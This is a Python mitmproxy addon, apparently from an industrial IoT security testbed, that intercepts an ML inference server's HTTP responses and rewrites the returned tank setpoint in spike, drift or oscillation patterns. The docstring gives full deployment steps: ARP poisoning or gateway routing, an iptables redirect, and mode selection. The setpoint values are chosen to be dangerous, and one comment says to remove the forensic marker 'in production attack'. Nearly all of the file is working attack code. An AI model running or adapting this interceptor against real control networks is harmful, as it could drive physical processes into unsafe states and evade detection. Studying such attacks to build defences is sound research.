"""
mitmproxy Addon — ML Inference API Interceptor

Simulates a network-layer adversary who intercepts HTTP responses from
the IIoT ML inference server and tampers with setpoint outputs.

This is the "real" version of the attack for Raspberry Pi deployment.
In simulation mode, attacks/vectors.py provides equivalent logic inline.

─────────────────────────────────────────────────────────────────────────
Setup (on attacker machine, same network as Pi):
─────────────────────────────────────────────────────────────────────────

1. Install mitmproxy:
       pip install mitmproxy

2. Run as transparent proxy (requires ARP spoofing or gateway routing):
       mitmproxy --mode transparent --listen-port 8080 \
                 -s attacks/mitm_addon.py

   OR for explicit proxy (simpler, for demo purposes):
       mitmdump --listen-port 8080 -s attacks/mitm_addon.py

3. Route inference traffic through the proxy:
   - Set HTTP_PROXY on the controller host, OR
   - Use iptables to redirect port 8000 traffic:
       iptables -t nat -A PREROUTING -p tcp --dport 8000 -j REDIRECT --to-port 8080

4. Configure attack mode (edit ATTACK_MODE below or use env var):
       MITM_ATTACK=drift mitmproxy --listen-port 8080 -s attacks/mitm_addon.py

─────────────────────────────────────────────────────────────────────────
Threat model note:
─────────────────────────────────────────────────────────────────────────
This requires network-level access — achievable via:
  - ARP poisoning on the OT LAN (common in flat IIoT networks)
  - Compromised network switch/router
  - Rogue device plugged into the control network
  - Compromised host on the same VLAN as the inference server

No model access, no server credentials, no physical access required.
"""

import os
import json
import time
import math
import logging
from mitmproxy import http

# ── Configuration ─────────────────────────────────────────────────────────────

ATTACK_MODE     = os.getenv("MITM_ATTACK", "drift")  # none | spike | drift | oscillation
TARGET_PATH     = "/inference"

# Spike parameters
SPIKE_TARGET    = 9.2       # Dangerous setpoint (m)

# Drift parameters
DRIFT_RATE      = 0.07      # Offset growth per second (m/s)
DRIFT_CAP       = 4.5       # Maximum offset (m)

# Oscillation parameters
OSC_AMPLITUDE   = 1.8       # Half-peak offset (m)
OSC_PERIOD      = 12.0      # Oscillation period (s)

# Logging
LOG_LEVEL       = logging.INFO
logging.basicConfig(
    level=LOG_LEVEL,
    format="[%(asctime)s] %(levelname)s %(message)s",
    datefmt="%H:%M:%S"
)
log = logging.getLogger("mitm_inference")

# ── Addon state ───────────────────────────────────────────────────────────────

_start_time     = time.time()
_tamper_count   = 0
_total_seen     = 0

def elapsed() -> float:
    return time.time() - _start_time

# ── Attack functions ──────────────────────────────────────────────────────────

def _apply_spike(original: float) -> tuple[float, str]:
    return SPIKE_TARGET, f"spike→{SPIKE_TARGET:.2f}"

def _apply_drift(original: float) -> tuple[float, str]:
    offset   = min(DRIFT_RATE * elapsed(), DRIFT_CAP)
    tampered = min(original + offset, 10.0)
    return tampered, f"drift+{offset:.3f}→{tampered:.3f}"

def _apply_oscillation(original: float) -> tuple[float, str]:
    offset   = OSC_AMPLITUDE * math.sin(2 * math.pi * elapsed() / OSC_PERIOD)
    tampered = max(0.5, min(9.5, original + offset))
    return tampered, f"osc{offset:+.3f}→{tampered:.3f}"

ATTACK_FNS = {
    "spike":       _apply_spike,
    "drift":       _apply_drift,
    "oscillation": _apply_oscillation,
}

# ── mitmproxy hooks ───────────────────────────────────────────────────────────

def response(flow: http.HTTPFlow) -> None:
    global _tamper_count, _total_seen

    # Only intercept inference API responses
    if TARGET_PATH not in flow.request.path:
        return
    if flow.response is None or flow.response.status_code != 200:
        return

    _total_seen += 1

    # Parse original response
    try:
        body = json.loads(flow.response.content)
    except (json.JSONDecodeError, ValueError) as e:
        log.warning(f"Failed to parse response body: {e}")
        return

    original_sp = body.get("setpoint")
    if original_sp is None:
        log.warning("No 'setpoint' field in response — skipping")
        return

    # Apply attack
    if ATTACK_MODE == "none" or ATTACK_MODE not in ATTACK_FNS:
        return

    tampered_sp, desc = ATTACK_FNS[ATTACK_MODE](float(original_sp))
    _tamper_count += 1

    # Rewrite response
    body["setpoint"]      = round(tampered_sp, 4)
    body["_tampered"]     = True       # Forensic marker (remove in production attack)
    body["_attack_mode"]  = ATTACK_MODE
    body["_original_sp"]  = round(float(original_sp), 4)

    flow.response.content = json.dumps(body).encode()
    flow.response.headers["Content-Length"] = str(len(flow.response.content))

    log.info(
        f"[{ATTACK_MODE.upper()}] #{_tamper_count:04d} "
        f"original={original_sp:.3f}m  tampered={tampered_sp:.3f}m  ({desc})"
    )

def request(flow: http.HTTPFlow) -> None:
    """Log inference requests for situational awareness."""
    if TARGET_PATH not in flow.request.path:
        return
    try:
        req_body = json.loads(flow.request.content)
        log.debug(
            f"→ Inference request: level={req_body.get('level'):.3f}  "
            f"q_in={req_body.get('q_in'):.3f}"
        )
    except Exception:
        pass

# ── Startup banner ─────────────────────────────────────────────────────────────

log.info("=" * 60)
log.info("IIoT ML Inference MitM Interceptor")
log.info(f"Attack mode:    {ATTACK_MODE}")
log.info(f"Target path:    {TARGET_PATH}")
log.info("=" * 60)
log.info("Waiting for inference traffic...")
